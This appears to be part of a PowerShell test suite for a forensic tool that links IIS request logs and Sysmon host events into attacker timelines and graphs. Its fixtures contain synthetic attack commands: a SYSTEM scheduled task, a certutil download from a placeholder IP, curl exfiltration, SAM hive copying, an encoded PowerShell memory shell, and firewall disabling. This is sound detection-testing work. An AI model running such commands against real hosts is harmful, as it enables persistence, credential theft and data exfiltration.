Check 'graph: host command becomes one cmd node' "$(@($g7.Data.nodes | ? { $_.lane -eq 'cmd' }).Count)/$(@($r7.Timeline | ? { $_.Source -eq 'HOST' }).Count)" '1/1'
$n7 = @{}; foreach ($x in $g7.Data.nodes) { $n7[$x.id] = $x }; $c7 = $n7[$cmd7.parent]; $w7 = $n7[$c7.parent]; $i7 = $n7[$w7.parent]
Check 'graph: host command <- page <- request <- IP' "$($c7.lane)/$($w7.lane)/$($i7.lane)/$($i7.label)" 'compiled/web/ip/203.0.113.10'
$env:NEMESIIS_GRAPH_CAP = '5'; $ntfs = Join-Path $root 'ntfs'
$rc = Run $ntfs @{ EventLogPath = "$ntfs\e"; FileSystemPath = "$ntfs\csv"; EventScan = 'Aggressive' }
Remove-Item Env:NEMESIIS_GRAPH_CAP -ErrorAction SilentlyContinue
$gc = Read-Graph "$ntfs\out"
Check 'graph: cap lowers the item count and warns' "$($gc.Data.meta.capped) $($rc.Text -match 'Attack_Timeline\.html shows \d+ of \d+ items')" 'True True'
if (Get-Command pwsh -ErrorAction SilentlyContinue) {      # optional: Windows PowerShell 7 reads the same payload
    & pwsh -NoProfile -ExecutionPolicy Bypass -File $tool -CompiledPath "$d\c" -IisLogPath "$d\l" -HttpErrPath "$d\h" -OutputDir "$d\out7" -EventScan None -HayabusaPath none -FileSystemPath none *> $null
    $g7 = Read-Graph "$d\out7"
    Check 'graph (PS 7): data block parses, schema 1' "$($g7.Data.schema)" '1'
    Check 'graph (PS 7): text cannot end the script block' "$(([regex]::Matches($g7.Html, '</script>')).Count)/$(([regex]::Matches($g7.Html, '<!--')).Count)" '2/0'
}
if (Get-Command node -ErrorAction SilentlyContinue) {      # developer check only: the page script must parse
    $js = [regex]::Matches($g.Html, '(?s)<script>(.*?)</script>')[0].Groups[1].Value; [IO.File]::WriteAllText("$root\page.js", $js)
    & node --check "$root\page.js" *> $null; Check 'graph: page script parses (node)' $LASTEXITCODE 0
}


'Requests without a page file'
$d = New-Case 'reqrows'; [void][IO.Directory]::CreateDirectory("$d\h")
[IO.File]::WriteAllLines("$d\l\u_ex.log", [string[]]@($hdr,
    (LogLine (At '10:00:00') "/'aaaa0001$tail" 200),
    (LogLine (At '10:00:05') "/'aaaa0002$tail" 200),
    (LogLine (At '10:00:09') "/'aaaa0003$tail" 404),
    (LogLine (At '10:10:00') "/'bbbb0001$tail" 200 '198.51.100.77')))
[IO.File]::WriteAllLines("$d\h\httperr1.log", [string[]]@('#Software: Microsoft HTTP API 2.0', '#Fields: date time c-ip c-port s-ip s-port cs-version cs-method cs-uri sc-status s-siteid s-reason s-queuename', "$($T0.AddMinutes(10).AddSeconds(2).ToString('yyyy-MM-dd HH:mm:ss')) 203.0.113.10 49152 10.0.0.5 80 HTTP/1.1 GET /(X(A))/x%E2%80%A8.aspx 400 1 URL -"))
$r = Run $d @{ HttpErrPath = "$d\h" }
$web = @($r.Timeline | ? { $_.Source -eq 'WEB' })
Check 'request only rows: one per attack request' $web.Count 4
Check 'request only rows: marked and with no action' "$(@($web | ? { $_.Match -eq 'No file' }).Count) $(@($web | ? { $_.Action }).Count)" '4 0'
Check 'request only rows: a 404 is kept' @($web | ? { $_.Status -eq '404' }).Count 1
Check 'request only rows: each carries its own IP' @($web | ? { $_.AttackerIPs -ne $_.SourceIP -or $_.IPCount -ne 1 }).Count 0
Check 'request only rows: never Code ran' @($r.Attackers | ? { $_.Result -like 'Code*' }).Count 0
Check 'request only rows: May have worked' (@($r.Attackers | ? { $_.IP -eq '203.0.113.10' })[0].Result) 'May have worked'
Check 'request only rows: refused listed, not a row' "$(@($web | ? { $_.Status -eq '400' }).Count) $(@($r.Unmatched_Requests | ? { $_.Note -like 'Refused*' }).Count)" '0 1'
Check 'request only rows: counted in the summary' ($r.Text -match 'No file 4') True
$g = Read-Graph "$d\out"
Check 'request only rows: graph lanes' "$(@($g.Data.nodes | ? { $_.lane -eq 'web' }).Count)/$(@($g.Data.nodes | ? { $_.lane -eq 'compiled' }).Count)" '4/0'
Check 'request only rows: graph edge strength 2' (@($g.Data.edges | ? { $_.strength -eq 2 }).Count -gt 0) True



'Broken process tree'
$d = New-Case 'brokentree'; [void][IO.Directory]::CreateDirectory("$d\e")
Add-Compiled $d 'default.aspx.a.compiled' (Code 'C') 'aaaa0001' (At '10:00:00')
[IO.File]::WriteAllLines("$d\l\u_ex.log", [string[]]@($hdr, (LogLine (At '10:00:00') "/'aaaa0001$tail" 200)))
$x = @(
    S1 '10:00:01.000' 601 "$sys32\cmd.exe" 'cmd /c schtasks /create /tn EdgeUpdate /tr "cmd /c net user" /sc minute /mo 30 /ru SYSTEM & schtasks /run /tn EdgeUpdate' $app 1 $w3 'w3wp.exe' $app
    S1 '10:00:21.000' 602 "$sys32\cmd.exe" 'cmd /c net user' $sys 603 "$sys32\svchost.exe" 'svchost' $sys
    S1 '10:00:04.000' 604 "$sys32\rundll32.exe" 'rundll32 -s ClientLibrary' $app 605 "$sys32\svchost.exe" 'svchost' $sys
    S1 '10:05:00.000' 606 "$sys32\certutil.exe" 'certutil -urlcache -f http://198.51.100.99/x C:\Windows\Temp\c.dat' $app 607 "$sys32\explorer.exe" 'explorer' $app)
[IO.File]::WriteAllText("$d\e\Sysmon.xml", "<Events>$($x -join '')</Events>")
$r = Run $d @{ EventLogPath = "$d\e"; EventScan = 'Aggressive' }
$task = @($r.Timeline | ? { $_.Source -eq 'HOST' -and $_.Details -like 'cmd /c net user*' })[0]
Check 'broken tree: the task command is linked to the attacker' "$($task.AttackerIPs) $($task.IPBasis -ne 'Time window only')" '203.0.113.10 True'
$he = @($r.Host_Events)
Check 'broken tree: known tools never become steps' @($r.Timeline | ? { $_.Details -like '*ClientLibrary*' -or $_.Details -like '*urlcache*' }).Count 0

'Full chain'
$sc = Import-PowerShellDataFile (Join-Path $PSScriptRoot 'Scenarios\FullChain.psd1')
$builder = Join-Path $PSScriptRoot 'Build-LabArtifacts.ps1'
$full = Join-Path $root 'full'
& $builder -Scenario (Join-Path $PSScriptRoot 'Scenarios\FullChain.psd1') -Out $full | Out-Null
& $tool -Path $full -EventScan Aggressive -FileSystemPath "$full\C\csv" -AmcachePath "$full\C\amc" -HayabusaPath "$full\Hayabusa.json" -OutputDir "$full\out" *> "$root\console-full.txt"
$r = @{ Text = [IO.File]::ReadAllText("$full\out\Summary.txt"); Console = [IO.File]::ReadAllText("$root\console-full.txt") }
foreach ($x in 'Timeline', 'Unmatched_Requests', 'All_Compiled_Files', 'Host_Events', 'Hayabusa_Alerts', 'Attackers', 'File_History', 'MITRE_Techniques') {
    $r[$x] = @(if (-not (Test-Path -LiteralPath "$full\out\$x.csv") -or [IO.File]::ReadAllText("$full\out\$x.csv") -like 'No results*') { @() } else { @(Import-Csv -LiteralPath "$full\out\$x.csv") })
}
$att = @{}; foreach ($a in $r.Attackers) { $att[$a.IP] = $a }
Check 'full chain: three attackers with their results' (@('A', 'B', 'C' | ? { $att[$sc.Attackers[$_]].Result -ne $sc.Truth[$_].Result }).Count) 0
Check 'full chain: request counts' "$($att[$sc.Attackers.A].AttackRequests)/$($att[$sc.Attackers.B].AttackRequests)/$($att[$sc.Attackers.C].AttackRequests)" "$($sc.Truth.A.Requests)/$($sc.Truth.B.Requests)/$($sc.Truth.C.Requests)"
$webA = @($r.Timeline | ? { $_.Source -eq 'WEB' -and $_.AttackerIPs -eq $sc.Attackers.A })
Check 'full chain: attacker A steps in order' (($webA | % { $_.RequestId }) -join ',') ((@($sc.Compiled | ? { $_.Attacker -eq 'A' } | % { $_.ID })) -join ',')
$i2 = 0; while ($i2 -lt $r.Timeline.Count -and -not ($r.Timeline[$i2].Source -eq 'WEB' -and $r.Timeline[$i2].RequestId -eq 'aaaa0002')) { $i2++ }
$prevWeb = @($r.Timeline[0..($i2 - 1)] | ? { $_.Source -eq 'WEB' })[-1]
Check 'full chain: step with command and read-back' "$($r.Timeline[$i2].Action)|$($prevWeb.Action)" 'FILE READ|COMMAND'
$lat = @($r.Timeline | ? { $_.Source -eq 'HOST' -and $_.Details -like '*\\FILE01\C$*' })[0]
Check 'full chain: lateral movement linked to A' "$($lat.AttackerIPs)|$($lat.IPBasis -ne 'Time window only')" "$($sc.Attackers.A)|True"
Check 'full chain: exfiltration linked to A' "$([bool]@($r.Timeline | ? { $_.Details -like '*curl -T*' -and $_.AttackerIPs -eq $sc.Attackers.A })) $([bool]@($r.Timeline | ? { $_.Details -like '*certutil -urlcache*' -and $_.AttackerIPs -eq $sc.Attackers.A }))" 'True True'
Check 'full chain: log clear reported' ([bool]($r.Text -match 'LOG CLEARED' -or @($r.Timeline | ? { $_.Action -eq 'LOG CLEARED' }).Count)) True
$task = @($r.Timeline | ? { $_.Details -eq $sc.Truth.TaskRunCommand })[0]
Check 'full chain: B task survives a broken tree' $task.AttackerIPs $sc.Attackers.B
Check 'full chain: noise is not tied to an attacker' @($r.Timeline | ? { $_.AttackerIPs -match '198\.51\.100\.(50|99)|192\.0\.2\.' }).Count 0
Check 'full chain: other attacks are not listed' @($r.Unmatched_Requests | ? { $_.URI -match 'OR\+1%3D1|jndi|/admin' -or $_.UserAgent -match 'jndi|sqlmap' }).Count 0
Check 'full chain: refused request listed, never a row' "$(@($r.Unmatched_Requests | ? { $_.Note -like 'Refused*' }).Count) $(@($r.Timeline | ? { $_.Status -eq '400' -or $_.URI -like '*x%E2%80%A8*' }).Count)" '1 0'
Check 'full chain: FILE01 events present' ([bool](@($r.Host_Events | ? { $_.Computer -eq 'FILE01' }).Count)) True
$u = @($r.Timeline | ? { $_.Action -eq 'FILE CREATED' -and $_.Details -like '*\upd.exe' })[0]
Check 'full chain: SHA1 from Amcache' "$($u.FileSHA1 -eq $sc.Amcache[0].SHA1) $($u.FileSHA1Source -like 'Amcache*')" 'True True'
$life = @($r.File_History | ? { $_.Path -eq '\Windows\Temp\upd.exe' })[0]
Check 'full chain: file life' "$([bool]$life.CreatedUtc) $([bool]$life.DeletedUtc)" 'True True'
$g = Read-Graph "$full\out"
$lanes = @($g.Data.nodes | % { $_.lane } | Select-Object -Unique)
$ids = @{}; $g.Data.nodes | % { $ids[$_.id] = $true }
Check 'full chain: graph' "$(@($sc.Truth.GraphLanes | ? { $_ -in $lanes }).Count) $(@($g.Data.edges | ? { -not ($ids.ContainsKey($_.from) -and $ids.ContainsKey($_.to)) }).Count) $(@($g.Data.nodes | ? { $_.lane -eq 'ip' }).Count)" "$($sc.Truth.GraphLanes.Count) 0 3"
Check 'ext: local user created' ([bool](@($r.Timeline | ? { $_.Details -like '*svc_help*' -and $_.MITRE -like '*T1136*' }).Count)) True
$mk = @($r.Timeline | ? { $_.Details -like '*machine.config*' })[0]; $sam = @($r.Timeline | ? { $_.Details -like '*SAM.hiv*' })[0]
Check 'ext: machine keys and hives copied' "$($mk.AttackerIPs) $($sam.AttackerIPs)" "$($sc.Attackers.A) $($sc.Attackers.A)"
Check 'ext: BITS job' ([bool](@($r.Timeline | ? { $_.Details -like '*job1*' -and $_.MITRE -like '*T1197*' }).Count)) True
$ws = @($r.Timeline | ? { $_.Action -eq 'FILE CREATED' -and $_.Details -like '*updates.aspx*' })[0]
Check 'ext: web shell' "$([bool]$ws) $(@($r.Timeline | ? { $_.CompiledFile -like '*updates.aspx*' }).Count)" 'True 0'
$memB64 = 'cHVibGljIHN0YXRpYyBjbGFzcyBOZW1lc0xhYk1lbW9yeVNoZWxs'
$dec = @($r.Timeline | ? { $_.Details -match '\[decoded:' })
$decCmd = @($dec | ? { $_.Details -like '*Compress-Archive*Finance.zip*' })
$decMem = @($dec | ? { $_.Details -like '*FromBase64String*' -and $_.Details -like "*$memB64*" })
$encRaw = @($r.Host_Events | ? { $_.CommandLine -match '\s-enc\s' })
Check 'ext: encoded PowerShell decoded' "$([bool]$decCmd.Count) $([bool]$decMem.Count) $($dec.Count -ge 3) $($encRaw.Count -ge 3)" 'True True True True'
Check 'ext: Host_Events keeps the raw encoded command line' "$(@($r.Host_Events | ? { $_.CommandLine -match '\[decoded:' }).Count) $(@($r.Host_Events | ? { $_.CommandLine -like '*Compress-Archive*Finance.zip*' }).Count)" '0 0'
$mem = @($r.Timeline | ? { $_.Payload -like "*$memB64*" -and $_.AttackerIPs -eq $sc.Attackers.A })
Check 'ext: base64 memory shell in A chain' "$($mem.Count) $(@($mem | ? { $_.Match -eq 'Exact' }).Count) $([bool]$decMem.Count)" '1 1 True'
Check 'ext: firewall disabled' ([bool](@($r.Timeline | ? { $_.Details -like '*advfirewall*' }).Count)) True
Check 'ext: old logs do not become steps' @($r.Timeline | ? { $_.Source -eq 'WEB' -and $_.EventTimeUtc -lt '2026-11-20' }).Count 0
$logFilesIn = @(Get-ChildItem "$full\C\inetpub\logs\LogFiles\W3SVC1" -Filter *.log) + @(Get-Item "$full\C\Windows\System32\LogFiles\HTTPERR\httperr1.log")
$logRows = 0; foreach ($f in $logFilesIn) { $logRows += @([IO.File]::ReadAllLines($f.FullName) | ? { $_ -and $_ -notlike '#*' }).Count }
Check 'ext: the tool read all logs' "$($logFilesIn.Count - 1) $([int]([regex]::Match($r.Console, '\[\+\] (\d+) log lines').Groups[1].Value) -eq $logRows)" '8 True'
$fullb = Join-Path $root 'full_before'
& $builder -Scenario (Join-Path $PSScriptRoot 'Scenarios\FullChain.psd1') -Out $fullb | Out-Null
Add-Content -LiteralPath "$fullb\C\inetpub\logs\LogFiles\W3SVC1\u_ex261114.log" -Value "2026-11-14 12:00:00 10.0.0.5 GET /Default.aspx - 80 - $($sc.Attackers.A) Mozilla/5.0 - 200 0 0 5"
& $tool -Path $fullb -EventScan Aggressive -FileSystemPath "$fullb\C\csv" -AmcachePath "$fullb\C\amc" -HayabusaPath "$fullb\Hayabusa.json" -OutputDir "$fullb\out" *> "$root\console-before.txt"
$attb = @{}; foreach ($a in @(Import-Csv "$fullb\out\Attackers.csv")) { $attb[$a.IP] = $a }
Check 'ext: old logs are counted' ([bool]([int]$attb[$sc.Attackers.A].RequestsBeforeAttack -gt 0)) True
$noc = Join-Path $root 'full_noc'
& $builder -Scenario (Join-Path $PSScriptRoot 'Scenarios\FullChain.psd1') -Out $noc -WithoutCompiled | Out-Null
& $tool -Path $noc -EventScan Aggressive -FileSystemPath "$noc\C\csv" -AmcachePath "$noc\C\amc" -HayabusaPath "$noc\Hayabusa.json" -OutputDir "$noc\out" *> "$root\console-noc.txt"
$att2 = @{}; foreach ($a in @(Import-Csv "$noc\out\Attackers.csv")) { $att2[$a.IP] = $a }
$g2 = Read-Graph "$noc\out"
Check 'full chain without .compiled: A and B still found' "$($att2[$sc.Attackers.A].Result)|$($att2[$sc.Attackers.B].Result)|$($att2[$sc.Attackers.C].Result)|$(@($g2.Data.nodes | ? { $_.lane -eq 'compiled' }).Count)" 'May have worked|May have worked|Tried only|0'

# Windows can keep a log open for a few seconds after it was read.
foreach ($try in 1..30) { try { Remove-Item -LiteralPath $root -Recurse -Force; break } catch { if ($try -eq 30) { "Could not delete $root" } else { Start-Sleep 1 } } }
if ($script:fail) { "`n$($script:fail) FAILED"; exit 1 } else { "`nAll checks passed" }
